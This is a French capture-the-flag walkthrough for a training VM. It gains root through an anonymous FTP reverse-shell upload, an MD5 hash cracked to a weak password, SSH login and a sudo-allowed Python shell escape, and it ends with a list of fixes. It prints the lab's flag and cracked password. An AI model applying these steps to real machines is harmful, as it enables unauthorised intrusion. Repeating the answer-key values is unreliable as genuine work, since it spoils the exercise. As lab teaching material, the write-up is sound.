# Privilege Escalation Project - 01-Local1

## Description

Ce projet consiste à exploiter une machine virtuelle pour obtenir un accès root. La machine virtuelle fournie, `01-Local1.ova`, doit être installée localement dans VirtualBox. L'objectif est de trouver un moyen d'accéder à la machine, d'obtenir l'accès root, et de récupérer le flag.

### Fichiers fournis

- **[01-Local1.ova](https://assets.01-edu.org/cybersecurity/local/01-Local.ova)** : Machine virtuelle à installer 

### SHA1 Checksums

- **01-Local1.ova** : `f3422f3364fd38e8183740f8f57fa951d3f6e0bf`

## Étapes pour obtenir l'accès root

### 1. Installation de la machine virtuelle

- Téléchargez et importez la machine virtuelle `[01-Local1.ova]` dans VirtualBox.
- Démarrez la machine virtuelle.

### 2. Découverte de l'adresse IP

- Utilisez `nmap` pour scanner le réseau local et trouver l'adresse IP de la machine virtuelle.

```bash
nmap [your_ip]
```

Result:
```sh
Nmap scan report for [target_ip] ([target_ip])
Host is up (0.00024s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

L'adresse IP de la machine virtuelle est [target_ip]

### 3. Accès via FTP

Connectez-vous au serveur FTP pour explorer les fichiers disponibles.

```bash
ftp [target_ip]
```

Téléversez un fichier reverse.php (celui present dans le repo) pour tester l'accès.
```bash
put reverse.php
```

### 4. Declencher le Reverse Shell:

On the attacker machine navigate to:
```url
http://[target_ip]/files/reverse.php
```

### 5. Exploration des fichiers
A partir du reverseshell listez les fichiers dans le répertoire /home
```bash
ls -a /home
```

Result
```sh
.
..
important.txt
shrek
```

Lisez le contenu du fichier important.txt
```bash
cat /home/important.txt
```

### 6. Recherche de scripts cachés
Recherchez un script nommé .runme.sh
```bash
find / -name ".runme.sh" 2>/dev/null
```
Lisez le contenu du script.
```bash
cat /.runme.sh
```
Result:
```sh
⠸⡇⠀⠿⡀⠀⠀⠀⣀⡴⢿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡀
⠀⠀⠀⠀⠑⢄⣠⠾⠁⣀⣄⡈⠙⣿⣿⣿⣿⣿⣿⣿⣿⣆
⠀⠀⠀⠀⢀⡀⠁⠀⠀⠈⠙⠛⠂⠈⣿⣿⣿⣿⣿⠿⡿⢿⣆
⠀⠀⠀⢀⡾⣁⣀⠀⠴⠂⠙⣗⡀⠀⢻⣿⣿⠭⢤⣴⣦⣤⣹⠀⠀⠀⢀⢴⣶⣆
⠀⠀⢀⣾⣿⣿⣿⣷⣮⣽⣾⣿⣥⣴⣿⣿⡿⢂⠔⢚⡿⢿⣿⣦⣴⣾⠸⣼⡿
⠀⢀⡞⠁⠙⠻⠿⠟⠉⠀⠛⢹⣿⣿⣿⣿⣿⣌⢤⣼⣿⣾⣿⡟⠉
⠀⣾⣷⣶⠇⠀⠀⣤⣄⣀⡀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⠀⠉⠈⠉⠀⠀⢦⡈⢻⣿⣿⣿⣶⣶⣶⣶⣤⣽⡹⣿⣿⣿⣿⡇
⠀⠀⠀⠀⠀⠀⠀⠉⠲⣽⡻⢿⣿⣿⣿⣿⣿⣿⣷⣜⣿⣿⣿⡇
⠀⠀ ⠀⠀⠀⠀⠀⢸⣿⣿⣷⣶⣮⣭⣽⣿⣿⣿⣿⣿⣿⣿⠇
⠀⠀⠀⠀⠀⠀⣀⣀⣈⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇
⠀⠀⠀⠀⠀⠀⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
    shrek:061fe5e7b95d5f98208d7bc89ed2d569
```
La sortie contient une chaîne cryptée à côté de shrek. Décryptons-la.

### 7. Décrypter le hachage du mot de passe :
Tout d'abord, vérifiez le modèle de hachage à l'aide d'un outil d'analyse de hachage, qui identifie le type de hachage MD5 ou MD4. Utilisez un outil de décryptage MD5 pour décrypter le hachage

Résultat :
```txt
youaresmart
```
### 8. Accès SSH
Connectez-vous à la machine via SSH avec l'utilisateur shrek
```bash
ssh shrek@[target_ip]
```

### 9. Vérification des privilèges sudo
Vérifions les commandes que l'utilisateur shrek peut exécuter avec sudo.
```bash
sudo -l
```
Result:
```sh
(root) NOPASSWD: /usr/bin/python3.5
```

### 10.Utiliser Python pour faire apparaître le shell racine :

- Exécuter Python en tant que root :
```bash
sudo /usr/bin/python3.5
```
- Dans le shell Python :
```bash
import os
os.system("/bin/bash")
```
### 11. Accès au répertoire root
Accédez au répertoire /root et listez les fichiers.
```bash
cd /root
ls -a
```
Lisez le contenu du fichier root.txt pour obtenir le flag.
```bash
cat root.txt
```
Result
```sh
  /$$$$$$    /$$     
 /$$$_  $$ /$$$$    
| $$$$\ $$|_  $$     
| $$ $$ $$  | $$    
| $$\ $$$$  | $$    
| $$ \ $$$  | $$    
|  $$$$$$/ /$$$$$$  
 \______/ |______/                                                                           
                                                                           
                                                                           
 /$$                                     /$$   /$$ /$$     /$$             
| $$                                    | $$  / $$/ $$   /$$$$             
| $$        /$$$$$$   /$$$$$$$  /$$$$$$ | $$ /$$$$$$$$$$|_  $$             
| $$       /$$__  $$ /$$_____/ |____  $$| $$|   $$  $$_/  | $$             
| $$      | $$  \ $$| $$        /$$$$$$$| $$ /$$$$$$$$$$  | $$             
| $$      | $$  | $$| $$       /$$__  $$| $$|_  $$  $$_/  | $$             
| $$$$$$$$|  $$$$$$/|  $$$$$$$|  $$$$$$$| $$  | $$| $$   /$$$$$$           
|________/ \______/  \_______/ \_______/|__/  |__/|__/  |______/           
                                                                           
                                                                           
                                                                                                                                                     
Congratulations, You have successfully completed the challenge!
Flag: 01Talent@nokOpA3eToFrU8r5sW1dipe2aky
```

## 🔓 Exploits utilisés
#### FTP ouvert : accès sans mot de passe → upload d’un reverse shell.
#### Exécution PHP via HTTP : exécution du reverse shell.
#### Fichier sensible lisible (important.txt) : fuite d'information.
#### Script caché (.runme.sh) : mot de passe hashé (MD5) récupérable.
#### Mot de passe faible (youaresmart) : crack facile via dictionnaire.
#### SSH actif avec mot de passe : connexion en tant que shrek.
#### Droits sudo mal configurés : shrek peut exécuter python3.5 en root.
#### Shell root obtenu via Python : accès à /root/root.txt (flag).

## 🛡️ Correctifs recommandés
#### 🔐 Désactiver FTP anonyme ou le remplacer par SFTP sécurisé.
#### 🚫 Bloquer l'exécution de fichiers uploadés (répertoire noexec).
#### 🧾 Restreindre les permissions des fichiers sensibles.
#### 🧠 Ne jamais laisser de hash MD5 accessible.
#### 🔑 Utiliser des mots de passe forts ou l'authentification par clé SSH.
#### 🔒 Désactiver l'accès SSH par mot de passe.
#### ⚠️ Ne pas autoriser sudo sur des interpréteurs (bash, python…).
#### 📊 Activer la journalisation et l’audit des accès root.